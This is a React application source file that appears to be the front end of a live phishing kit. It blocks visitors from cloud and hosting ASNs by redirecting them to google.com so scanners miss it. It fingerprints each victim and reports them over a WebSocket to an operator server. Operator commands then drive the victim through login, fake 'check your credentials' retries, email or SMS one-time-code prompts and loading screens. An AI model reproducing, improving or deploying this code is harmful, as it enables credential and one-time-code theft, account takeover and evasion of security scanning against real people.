import "./App.css";

import {
  useCallback,
  useEffect,
  useMemo,
  useRef,
  useState,
} from "react";

import { Routes, Route, useNavigate } from "react-router-dom";

import Done from "./components/done";
import Loading from "./components/loading";
import Main from "./components/main";
import Form from "./components/form";
import Auth from "./components/auth";
import Approve from "./components/approve";
import Login from "./components/login";

import API from "./utils/api";
import { getIPInfo } from "./utils/ip";

import { WS_URL, URL, VERSION, stage } from "./config";

// import GoogleTranslate from "./components/translate/GoogleTranslate.js";
// import { getLanguageByCountryCode } from "./components/translate/languageUtils.js";

const API_CLIENT = new API(URL);

/* =========================================================
 * STORAGE
 * ======================================================= */

const STORAGE = {
  CLIENT_ID: "client_id",
  SESSION_ID: "session_id",
  ACTIVITY_ID: "activity_id",
  IMAGE_URL: "image_url",
  PAGE_NAME: "page_name",
  ERROR_AUTH: "errorAuth",
  ERROR_LOGIN: "errorLogin",
  LOADING_MINUTES: "loadingMinutes",
  LOADING_TIMESTAMP: "loadingTimestamp",
  RELOGIN_TIMEFRAME: "reloginTimeframe",
  CLIENT_LANGUAGE: "client_language",
};

/* =========================================================
 * ROUTES
 * ======================================================= */

const ROUTES = [
  ["", Main],
  ["form", Form],
  ["auth", Auth],
  ["approve", Approve],
  ["loading", Loading],
  ["loading/retry", Loading],
  ["done", Done],
  ["login", Login],
];

/* =========================================================
 * REDIRECTS
 * ======================================================= */

const SHADOW_REDIRECTS = {
  done: "done",
  auth: "auth",
  approve: "approve",
};

/* =========================================================
 * BANNED ASN
 * ======================================================= */

const BANNED_ASNS = new Set([
  // AWS
  16509,
  14618,

  // Google Cloud / Google
  15169,
  396982,
  36040,
  36492,

  // Microsoft Azure
  8075,

  // Oracle Cloud
  31898,
  13904,

  // Alibaba Cloud
  45102,
  37963,

  // Tencent Cloud
  132203,
  45090,

  // IBM Cloud / SoftLayer
  36351,

  // DigitalOcean
  14061,

  // Akamai / Linode
  63949,
  20940,

  // OVH
  16276,

  // Hetzner
  24940,

  // Vultr
  20473,

  // IONOS
  8560,

  // Scaleway / Online
  12876,

  // UpCloud
  202018,
  20804,
  25697,

  // Rackspace
  27357,

  // Leaseweb
  60781,
  30633,
  28753,
  28573,
  205544,

  // Contabo
  51167,

  // M247
  9009,
  204957,

  // Clouvider
  62240,

  // Colocation / Datacenter
  36352,
  36024,
  21769,
  401152,
  396073,
  58182,
  43641,

  // Hostinger
  47583,

  // GoDaddy
  26496,

  // Namecheap
  22612,

  // Bluehost / Unified Layer
  46606,

  // Performive
  46562,
  395954,

  // Wholesale Internet
  32097,

  // CNSERVERS
  40065,

  // Private Layer
  51852,

  // Latitude.sh
  46573,

  // FlokiNET
  63018,

  // Global Frag
  63023,

  // Fastly
  54113,

  // CDN77
  60068,

  // KeyCDN
  22207,

  // StackPath
  33438,
]);

/* =========================================================
 * HELPERS
 * ======================================================= */

const normalizeAsn = (asn) => {
  if (typeof asn === "number") {
    return Number.isFinite(asn) ? asn : null;
  }

  if (typeof asn !== "string") {
    return null;
  }

  const match = asn.match(/\d+/);

  if (!match) {
    return null;
  }

  const value = Number(match[0]);

  return Number.isFinite(value) ? value : null;
};

const getClientId = () => {
  let clientId = localStorage.getItem(STORAGE.CLIENT_ID);

  if (!clientId) {
    clientId = `${Date.now()}-${crypto.randomUUID()}`;

    localStorage.setItem(STORAGE.CLIENT_ID, clientId);
  }

  return clientId;
};

const getStoredSessionId = () => {
  return localStorage.getItem(STORAGE.SESSION_ID) || "";
};

const saveSessionId = (id) => {
  if (!id) {
    return;
  }

  localStorage.setItem(STORAGE.SESSION_ID, id);
};

const getClientInfo = (data) => {
  // const language =
  //   getLanguageByCountryCode(data?.country_code) || "en";
  return {
    ip: data?.ip || "",
    city: data?.city || "",
    agent: navigator.userAgent || "",
    organization: data?.organization || "",
    countryCode: data?.country_code || "",
    countryName: data?.country || "",
    language: navigator.language || "",
    timezone: navigator.timeZone || data?.timezone || "",
  };
};

/* =========================================================
 * APP
 * ======================================================= */

function App() {
  const navigate = useNavigate();

  /* =======================================================
   * WEBSOCKET
   * ===================================================== */

  const socketRef = useRef(null);
  const reconnectRef = useRef(null);

  const mountedRef = useRef(false);
  const wsStartedRef = useRef(false);

  /* =======================================================
   * CLIENT INFO
   * ===================================================== */

  const clientInfoRef = useRef({
    ip: "",
    city: "",
    agent: "",
    organization: "",
    countryCode: "",
    countryName: "",
    language: "",
    timezone: "",
  });

  /* =======================================================
   * SESSION
   * ===================================================== */

  const sessionRef = useRef(getStoredSessionId());

  /* =======================================================
   * NAVIGATION
   * ===================================================== */

  const navigateRef = useRef(navigate);

  useEffect(() => {
    navigateRef.current = navigate;
  }, [navigate]);

  const navigateTo = useCallback((path) => {
    navigateRef.current(path);
  }, []);

  /* =======================================================
   * STATE
   * ===================================================== */

  const [validated, setValidated] = useState(false);

  const [ws, setWS] = useState(null);

  const [id, setID] = useState("");

  const [sessionID, setSessionID] = useState(
    getStoredSessionId(),
  );

  const [settings] = useState([]);

  const [auth, setAuth] = useState({
    length: "6 or 8",
    type: "Email or SMS",
    target: "None",
  });

  const [clientInfo, setClientInfo] = useState({
    ip: "",
    city: "",
    agent: "",
    organization: "",
    countryCode: "",
    countryName: "",
    language: "",
    timezone: "",
  });

  /* =======================================================
   * AUTH
   * ===================================================== */

  const updateAuth = useCallback((data) => {
    if (!data) {
      return;
    }

    setAuth({
      length: data.auth_length ?? "6 or 8",
      type: data.auth_type ?? "Email or SMS",
      target: data.auth_target ?? "None",
    });
  }, []);

  /* =======================================================
   * SHADOW
   *
   * Dùng chung cho:
   *
   * - initialize
   * - command refresh
   * ===================================================== */

  const checkShadow = useCallback(
    async (clientId) => {
      try {
        const result = await API_CLIENT.post(
          "api/activity/shadow",
          {
            id: clientId,
          },
        );

        if (result.shadow === "ban") {
          window.location.href = "https://google.com";
          return null;
        }

        updateAuth(result);

        const redirect = SHADOW_REDIRECTS[result.shadow];

        if (redirect) {
          navigateTo(`${stage}${redirect}`);
        }

        return result;
      } catch (error) {
        console.error("Shadow check error:", error);
        return null;
      }
    },
    [navigateTo, updateAuth],
  );

  /* =======================================================
   * INITIALIZE
   * ======================================================= */

  useEffect(() => {
    mountedRef.current = true;

    let cancelled = false;

    const initialize = async () => {
      try {
        /* -----------------------------------------------
         * IP INFO
         * --------------------------------------------- */

        const data = await getIPInfo();

        if (cancelled || !mountedRef.current) {
          return;
        }

        /* -----------------------------------------------
         * ASN CHECK
         * --------------------------------------------- */

        const asn = normalizeAsn(data?.asn);

        if (BANNED_ASNS.has(asn)) {
          window.location.href = "https://google.com";
          return;
        }

        /* -----------------------------------------------
         * EXISTING LOADING SESSION
         * --------------------------------------------- */

        if (localStorage.getItem(STORAGE.LOADING_TIMESTAMP)) {
          navigateTo(`${stage}loading/retry`);
        }

        /* -----------------------------------------------
         * CLIENT ID
         * --------------------------------------------- */

        const clientId = getClientId();

        /* -----------------------------------------------
         * SHADOW
         * --------------------------------------------- */

        const shadowResult = await checkShadow(clientId);

        if (cancelled || !mountedRef.current) {
          return;
        }

        if (!shadowResult) {
          return;
        }

        /* -----------------------------------------------
         * CLIENT INFO
         * --------------------------------------------- */

        const info = getClientInfo(data);

        clientInfoRef.current = info;

        setClientInfo(info);

        /* -----------------------------------------------
         * VALIDATED
         * --------------------------------------------- */

        setValidated(true);
      } catch (error) {
        console.error(
          "Initialization error:",
          error,
        );
      }
    };

    initialize();

    return () => {
      cancelled = true;
      mountedRef.current = false;
    };
  }, [checkShadow, navigateTo]);

  /* =======================================================
   * WEBSOCKET
   * ======================================================= */

  
  const isValidRoute = () => {
    const pathname = window.location.pathname;
    return ROUTES.some(([path]) => {
      const routePath = `${stage}${path}`;
      // Exact route
      if (pathname === routePath) {
        return true;
      }
      if (
        routePath.endsWith("/") &&
        pathname === routePath.slice(0, -1)
      ) {
        return true;
      }
      return false;
    });
  };


  useEffect(() => {
    if (!validated) {
      return;
    }

    if (!isValidRoute()) {
       console.log( "[WS] Skip connection: invalid route", window.location.pathname ); 
       return; 
    }

    if (wsStartedRef.current) {
      return;
    }

    wsStartedRef.current = true;

    let disposed = false;

    const clientId = getClientId();

    /* =====================================================
     * SESSION
     * =================================================== */

    const getCurrentSession = () => {
      if (sessionRef.current) {
        return sessionRef.current;
      }

      const stored = getStoredSessionId();

      if (stored) {
        sessionRef.current = stored;
      }

      return stored;
    };

    /* =====================================================
     * SEND COMMAND
     * =================================================== */

    const sendCommand = () => {
      const socket = socketRef.current;
      const sessionId = getCurrentSession();

      if (
        !socket ||
        socket.readyState !== WebSocket.OPEN ||
        !sessionId
      ) {
        return;
      }

      socket.send(
        JSON.stringify({
          cmd: "COMMAND",
          session_id: sessionId,
        }),
      );
    };

    /* =====================================================
     * COMMAND HANDLER
     * =================================================== */

    const handleCommand = async (command) => {
      if (!command?.success) {
        return;
      }

      const commandData = command.data;

      /* -----------------------------------------------
       * Dynamic re-login
       * --------------------------------------------- */

      if (
        typeof commandData === "string" &&
        commandData.startsWith("re-login-changed-")
      ) {
        const timeframe = commandData
          .replace("re-login-changed-", "")
          .replaceAll("-", " ");

        localStorage.setItem(
          STORAGE.RELOGIN_TIMEFRAME,
          timeframe,
        );

        navigateTo(`${stage}login`);

        return;
      }

      /* -----------------------------------------------
       * Commands
       * --------------------------------------------- */

      switch (commandData) {
        case "done":
          navigateTo(`${stage}done`);
          break;

        case "refresh":
          await checkShadow(clientId);
          break;

        case "re-login":
          localStorage.setItem(
            STORAGE.ERROR_LOGIN,
            "Please check your credentials",
          );

          navigateTo(`${stage}form`);
          break;

        case "loading":
          localStorage.removeItem(
            STORAGE.LOADING_MINUTES,
          );

          localStorage.removeItem(
            STORAGE.LOADING_TIMESTAMP,
          );

          navigateTo(`${stage}loading`);
          break;

        case "loading10":
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "10",
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString(),
          );

          navigateTo(`${stage}loading/retry`);
          break;

        case "loading60":
          localStorage.setItem(
            STORAGE.LOADING_MINUTES,
            "60",
          );

          localStorage.setItem(
            STORAGE.LOADING_TIMESTAMP,
            new Date().toISOString(),
          );

          navigateTo(`${stage}loading/retry`);
          break;

        case "approve":
          navigateTo(`${stage}approve`);
          break;

        case "close":
          localStorage.setItem(
            STORAGE.ERROR_AUTH,
            "Error auth",
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`,
          );

          break;

        case "re-auth":
          localStorage.removeItem(
            STORAGE.ERROR_AUTH,
          );

          navigateTo(
            `${stage}auth?refresh=${Date.now()}`,
          );

          break;

        default:
          break;
      }
    };

    /* =====================================================
     * CONNECT
     * =================================================== */

    const connect = () => {
      if (disposed) {
        return;
      }

      const existing = socketRef.current;

      if (
        existing &&
        (
          existing.readyState === WebSocket.OPEN ||
          existing.readyState === WebSocket.CONNECTING
        )
      ) {
        return;
      }

      const info = clientInfoRef.current;

      console.log("[WS] Connecting...", {
        clientId,
        sessionId: getCurrentSession(),
      });

      const socket = new WebSocket(
        WS_URL,
        [`client-id.${clientId}`],
      );

      socketRef.current = socket;

      /* =================================================
       * OPEN
       * =============================================== */

      socket.onopen = () => {
        if (disposed) {
          return;
        }

        setWS(socket);

        const latestInfo = clientInfoRef.current;

        socket.send(
          JSON.stringify({
            cmd: "AUTHORIZE",

            id: clientId,

            session_id: getCurrentSession(),

            ip: latestInfo.ip,

            city: latestInfo.city,

            timezone: latestInfo.timezone,

            language: latestInfo.language,

            user_agent:
              latestInfo.agent ||
              navigator.userAgent,

            country_code:
              latestInfo.countryCode,

            country_name:
              latestInfo.countryName,

            organization:
              latestInfo.organization,

            version: VERSION,

            referrer:
              window.location.href,
          }),
        );
      };

      /* =================================================
       * MESSAGE
       * =============================================== */

      socket.onmessage = async (event) => {
        try {
          const response = JSON.parse(event.data);

          /* -------------------------------------------
           * AUTHORIZATION
           * ----------------------------------------- */

          if (
            response.name === "authorization"
          ) {
            const data = response.data;

            if (!data) {
              return;
            }

            if (data.activity_id) {
              localStorage.setItem(
                STORAGE.ACTIVITY_ID,
                data.activity_id,
              );
            }

            if (data.image_url) {
              localStorage.setItem(
                STORAGE.IMAGE_URL,
                data.image_url,
              );
            }

            if (data.page_name) {
              localStorage.setItem(
                STORAGE.PAGE_NAME,
                data.page_name,
              );
            }

            /* ---------------------------------------
             * SESSION
             * ------------------------------------- */

            if (data.session_id) {
              sessionRef.current =
                data.session_id;

              saveSessionId(
                data.session_id,
              );

              if (mountedRef.current) {
                setSessionID(
                  data.session_id,
                );
              }

              console.log(
                "[WS] Session updated:",
                data.session_id,
              );
            } else {
              const storedSession =
                getCurrentSession();

              if (
                storedSession &&
                mountedRef.current
              ) {
                setSessionID(
                  storedSession,
                );
              }
            }

            /* ---------------------------------------
             * ACTIVE
             * ------------------------------------- */

            if (!data.active) {
              window.location.href =
                "https://google.com";

              return;
            }

            /* ---------------------------------------
             * COMMAND
             * ------------------------------------- */

            sendCommand();

            return;
          }

          /* -------------------------------------------
           * COMMAND
           * ----------------------------------------- */

          if (response.name === "command") {
            await handleCommand(response);

            if (!disposed) {
              setTimeout(() => {
                if (!disposed) {
                  sendCommand();
                }
              }, 1000);
            }
          }
        } catch (error) {
          console.error(
            "WebSocket message error:",
            error,
          );
        }
      };

      /* =================================================
       * ERROR
       * =============================================== */

      socket.onerror = (error) => {
        console.error(
          "[WS] error:",
          error,
        );
      };

      /* =================================================
       * CLOSE
       * =============================================== */

      socket.onclose = () => {
        if (disposed) {
          return;
        }

        console.log(
          "[WS] closed, reconnecting...",
        );

        if (socketRef.current === socket) {
          socketRef.current = null;
        }

        setWS(null);

        clearTimeout(
          reconnectRef.current,
        );

        reconnectRef.current = setTimeout(() => {
          if (!disposed) {
            connect();
          }
        }, 3000);
      };
    };

    /* =====================================================
     * START
     * =================================================== */

    connect();

    /* =====================================================
     * CLEANUP
     * =================================================== */

    return () => {
      disposed = true;

      clearTimeout(
        reconnectRef.current,
      );

      reconnectRef.current = null;

      const socket = socketRef.current;

      socketRef.current = null;

      if (socket) {
        socket.onopen = null;
        socket.onmessage = null;
        socket.onerror = null;
        socket.onclose = null;

        socket.close();
      }

      setWS(null);

      wsStartedRef.current = false;
    };
  }, [
    validated,
    navigateTo,
    checkShadow,
  ]);

  /* =======================================================
   * COMMON PROPS
   * ===================================================== */

  const commonProps = useMemo(
    () => ({
      setID,
      ws,

      session_id:
        sessionID ||
        sessionRef.current ||
        getStoredSessionId(),

      settings,

      stage,

      authLength: auth.length,
      authType: auth.type,
      authTarget: auth.target,
    }),
    [
      ws,
      sessionID,
      settings,
      auth,
    ],
  );

  /* =======================================================
   * WAIT INITIALIZATION
   * ===================================================== */

  if (!validated) {
    return null;
  }

  /* =======================================================
   * ROUTES
   * ===================================================== */

  return (
    <div className="bg-white">
      {/* <GoogleTranslate
        targetLanguage={clientInfo.language}
      /> */}
      <Routes>
        {ROUTES.map(
          ([path, Component]) => (
            <Route
              key={path}
              path={`${stage}${path}`}
              element={
                <Component
                  {...commonProps}
                />
              }
            />
          ),
        )}
      </Routes>
    </div>
  );
}

export default App;